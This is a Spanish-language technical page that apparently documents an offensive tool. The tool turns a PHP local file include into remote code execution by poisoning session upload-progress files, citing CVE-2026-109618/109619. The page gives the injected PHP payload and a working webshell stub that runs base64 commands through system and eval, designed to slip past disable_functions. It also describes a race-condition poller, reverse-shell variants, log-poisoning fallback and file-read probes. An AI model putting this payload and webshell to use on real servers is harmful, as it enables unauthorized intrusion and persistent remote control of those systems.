# Cómo funciona

La cadena abusa de una función de PHP pensada para barras de progreso de
subida. No hay exploit de memoria ni payload que viaje en la URL: el bloque
PHP acaba *dentro de un fichero de sesión*, y el `include()` del objetivo lo
ejecuta.

Afecta a los CVE-2026-109618 / CVE-2026-109619. El segundo es el mismo
mecanismo sin depender de la barra de progreso.

## El truco

Cuando llega un `multipart/form-data` con el campo
`PHP_SESSION_UPLOAD_PROGRESS`, PHP arranca la sesión y serializa el estado de
la subida así:

```
upload_progress_<valor del campo>|a:5:{s:10:"start_time";i:...}
```

El valor se copia **como nombre de variable** sin escapar. Si el valor lleva
`<?php ... ?>`, el fichero de sesión pasa a ser un script PHP válido:

```php
upload_progress_<?php echo 'NA_S';system(base64_decode('aWQ='));echo 'NA_E'; ?>|a:5:{...}
```

El comando va en base64 para que comillas, `|`, saltos de línea o `?>` no
rompan la serialización.

## La ventana

El fichero existe mientras dura la subida y desaparece al terminar
(`session.upload_progress.cleanup = On`, el valor por defecto). Por eso el
cuerpo se manda en trozos pequeños con pausas: la ventana queda abierta y,
mientras, el poller pide `?page=<save_path>/sess_<sid>` hasta que el bloque
se ejecuta.

- El `sid` se fija en la cookie `PHPSESSID`, así que se sabe la ruta exacta a
  incluir.
- Un nonce rodea la salida (`NA_S ... NA_E`): se descarta todo lo demás de la
  página y no hay falsos positivos cuando el HTML también imprime el comando.
- Si `cleanup = Off`, el fichero se queda y la ventana no hace falta: basta
  con leerlo después.

## Paso a paso

1. **Huella**: cabeceras, `X-Powered-By`, sistema operativo (por `Server`),
   generador de sesión y, si existe, `phpinfo` (para `save_path`,
   `disable_functions`, `open_basedir`).
2. **Descubrimiento**: `diagnose` prueba candidatos con una ruta imposible.
   Un parámetro ignorado devuelve el mismo cuerpo; uno que es `include()`
   rompe la salida o la lee. Solo hay `confirmed` cuando `/etc/passwd`,
   `php://filter` o `C:/Windows/win.ini` se han leído de verdad.
3. **Ventana**: `POST` multipart lento con el bloque PHP en
   `PHP_SESSION_UPLOAD_PROGRESS` y un fichero de relleno.
4. **Poller**: `GET` sobre la ruta de sesión con el parámetro ganador, en
   varios hilos, hasta ver los marcadores.
5. **Stub**: si la ventana entra, se planta `phpwn_<hex>.php` junto a las
   sesiones. Desde ahí cada comando es una sola petición, sin carrera.

## Por qué un stub de dos ganchos

La carrera gasta decenas de peticiones y puede fallar por un pico de carga.
El stub solo se escribe cuando ya hay RCE confirmado, así que si falla no se
deja nada. Y responde a dos ganchos:

```php
<?php $m=isset($_GET['m'])?$_GET['m']:'';echo $m,'_S';
if(isset($_GET['p'])){eval(base64_decode($_GET['p']));}
elseif(isset($_GET['c'])){@system(base64_decode($_GET['c']));}
echo $m,'_E';?>
```

- `c`: el comando de siempre, por `system(base64_decode(...))`.
- `p`: PHP puro por `eval`. `eval` es construcción del lenguaje, no función:
  `disable_functions` no la toca. Cuando el objetivo apaga `system`, `exec`
  y compañía (el servicio `hardened` del laboratorio), el gancho `p` sigue
  respondiendo.

`.upload`, `.download` y `--php` van por el gancho `p`. El plantado del stub
también se verifica por `p`, así que un objetivo endurecido no se queda sin
stub.

El stub no se borra solo: `--clean` lo elimina al terminar, `.cleanup` desde
la shell, o `rm` a mano. En [Seguridad](../SECURITY.md) está qué queda en el
objetivo.

## Reverse shell

`revshell` no inventa nada nuevo: reutiliza la cadena para ejecutar una
variante de payload (`bash`, `nc` con `mkfifo`, `nc -e`, `python3`, `sh` y,
en Windows, PowerShell) envuelta en `nohup ... &`, de modo que la petición
PHP vuelve al instante y el proceso llama a tu listener. El listener es un
socket crudo dentro de la propia herramienta: nada de abrir `nc` aparte.

## Fallback de log

Si el fichero de sesión no se puede alcanzar (rutas raras, `open_basedir`,
permisos), se prueba a escribir el bloque en el access log y a incluirlo.
Funciona cuando el log es legible por el servidor y está en una ruta
predecible; `--no-fallback` lo desactiva. Con `--php`, el bloque que viaja en
el `User-Agent` es de eval, no de `system`.

## Por qué el descubrimiento es aparte

Los toolkits a ciegas elegían un parámetro de la página y disparaban la
carrera. Contra un router (Laravel, Symfony, un front controller) todos los
parámetros se ignoran y el resultado era «no command output» tras 60
peticiones. Aquí la carrera solo se paga cuando `diagnose` ha visto una
reacción real.
